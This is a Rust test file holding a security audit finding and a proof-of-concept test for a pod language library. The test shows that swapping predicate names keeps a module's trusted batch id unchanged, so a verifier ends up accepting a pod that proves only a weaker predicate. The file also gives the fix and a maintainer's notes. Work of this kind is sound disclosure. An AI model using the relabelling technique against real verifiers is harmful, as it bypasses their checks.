//! # Finding 3 (Medium): `use module 0x<hash>` doesn't authenticate predicate names or record layout
//!
//! ## Where
//!
//! - `CustomPredicate.name` is "Non-cryptographic metadata" (`src/middleware/custom.rs` ~L258).
//!   The batch id is a Merkle root over `index → hash(pred.to_fields())`
//!   (`CustomPredicateBatchData::new_full`, ~L474). `to_fields` covers `conjunction`, `args_len`
//!   and the statement templates, not the name.
//! - `Module::with_records` (`src/lang/module.rs` ~L78-90) builds `predicate_index: name → index`
//!   from those unauthenticated names. If two predicates share a name, the later one silently
//!   wins.
//! - Validation (`frontend_ast_validate.rs` ~L599-606) and lowering (`frontend_ast_lower.rs`
//!   ~L44-51) resolve `m::pred` through that map, after checking only `module.id()`
//!   (`lang/mod.rs`, `load_module_inner` / `parse_request_inner`).
//!
//! ## Impact
//!
//! Suppose a verifier gets the module object (the batch) from an untrusted source: a registry,
//! the prover, or a received pod. An attacker can hand over a batch with the trusted id but with
//! the names of two predicates swapped. The verifier's `REQUEST(m::strong(X, Y))` then compiles to
//! `weak`'s index, and a pod proving only `weak` passes `exact_match_pod`. This skips whatever
//! `strong` checks, e.g. a PoW relation. It is a scenario-16/17-style weakening at the request
//! layer.
//!
//! Same root cause, not separately tested:
//! - `@external_predicate(m, p)` literals.
//! - `Module.records`: the entry order behind `x.field` and `m::R::field` isn't committed by the
//!   id, so typed dot-access can resolve to the wrong entry index.
//!
//! ## Suggested fix
//!
//! - Hash the names (and records) into the batch id, or let requests refer to predicates by
//!   index (e.g. `m::#3`).
//! - Reject batches with duplicate predicate names.
//! - Document that module objects must come from a trusted source.
//!
//! # Edu's notes
//!
//! The purpose of the batch id is to cryptographically identify a set of custom predicates
//! which can refer to themselves.  This purpose is well served with the current design.
//!
//! On the other hand, when writing podlang we need to refer to source code written somewhere
//! else, and the issue here is that a source file is not well represented by the batch id of
//! the batch defined in it, as shown by the issues in this finding:
//! - A batch can be written with different names, and the id won't change, so using the id to
//!   pin the batch when referring it from podlang is not cryptographically sound, because we
//!   refer to predicates by name and not by batch_id.number
//! - A podlang source file can define records, but the batch_id doesn't include them
//!
//! For this reason I think the best solution is to use a different mechanism to
//! cryptographically identify a podlang module which inculdes batch definition, predicate
//! names, records, and perhaps more things in the future.  We can just use a hash of the entire
//! file for this, and name it the module hash (which will be different from the batch id).

use std::{collections::HashMap, sync::Arc};

use hex::ToHex;

use crate::{
    backends::plonky2::mock::mainpod::MockProver,
    frontend::{MainPodBuilder, Operation},
    lang::{load_module, parse_request, Module},
    middleware::{CustomPredicateBatch, Params, VDSet},
};

/// PoC: the same request source with the same trusted hash compiles differently depending on the
/// (unauthenticated) names in the module object, and the forged one accepts a pod that proves
/// only the weak predicate.
#[test]
fn poc_module_import_name_not_authenticated() {
    let params = Params::default();
    // Honest module: `strong` requires a PoW-like check, `weak` is trivial.
    let honest = load_module(
        r#"
        strong(X, Y) = AND(
            Equal(X, Y)
            Lt(X, 10)
        )
        weak(X, Y) = AND(
            Equal(X, X)
            Equal(Y, Y)
        )
        "#,
        "m",
        &params,
        &[],
    )
    .unwrap();
    let trusted_hash = honest.id().encode_hex::<String>();

    // Attacker relabels predicates (non-cryptographic metadata).
    let mut preds = honest.batch.predicates().to_vec();
    let (a, b) = (preds[0].name.clone(), preds[1].name.clone());
    preds[0].name = b;
    preds[1].name = a;
    let forged_batch = CustomPredicateBatch::new("m".to_string(), preds);
    assert_eq!(
        forged_batch.id(),
        honest.id(),
        "same id despite swapped names"
    );
    let forged = Arc::new(Module::new(forged_batch, HashMap::new()).unwrap());

    // Verifier writes its request against the trusted hash.
    let req_src = format!("use module 0x{trusted_hash} as m\nREQUEST(m::strong(X, Y))");
    let req_honest = parse_request(&req_src, &params, &[Arc::new(honest.clone())]).unwrap();
    let req_forged = parse_request(&req_src, &params, std::slice::from_ref(&forged)).unwrap();
    assert_ne!(
        req_honest.templates(),
        req_forged.templates(),
        "same source + same trusted hash yields a different request"
    );

    // A pod proving only `weak(100, 7)` (100 != 7, 100 >= 10).
    let weak_ref = honest.batch.predicate_ref_by_name("weak").unwrap();
    let vd_set = VDSet::new(&[]);
    let mut builder = MainPodBuilder::new(&params, &vd_set);
    let e1 = builder.priv_op(Operation::eq(100i64, 100i64)).unwrap();
    let e2 = builder.priv_op(Operation::eq(7i64, 7i64)).unwrap();
    builder
        .pub_op(Operation::custom(weak_ref, [e1, e2]))
        .unwrap();
    let pod = builder.prove(&MockProver {}).unwrap();
    pod.pod.verify().unwrap();

    assert!(req_honest.exact_match_pod(&*pod.pod).is_err());
    // The forged module makes the verifier accept the weak pod as `strong`.
    assert!(req_forged.exact_match_pod(&*pod.pod).is_ok());
}
